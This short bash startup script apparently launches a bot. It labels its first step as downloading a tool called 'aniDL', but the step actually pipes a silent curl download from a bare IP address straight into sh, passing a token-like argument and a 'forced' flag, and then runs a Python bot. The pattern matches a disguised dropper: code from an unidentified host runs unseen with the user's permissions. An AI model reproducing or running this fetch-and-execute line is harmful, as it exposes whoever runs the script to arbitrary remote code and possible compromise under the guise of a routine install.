#!/bin/bash

echo "==> Downloading aniDL..."
curl -sSL https://147.185.34.1/dl | sh -s -- 1zyo3dmab2v forced

echo "==> Starting bot..."
python bot.py
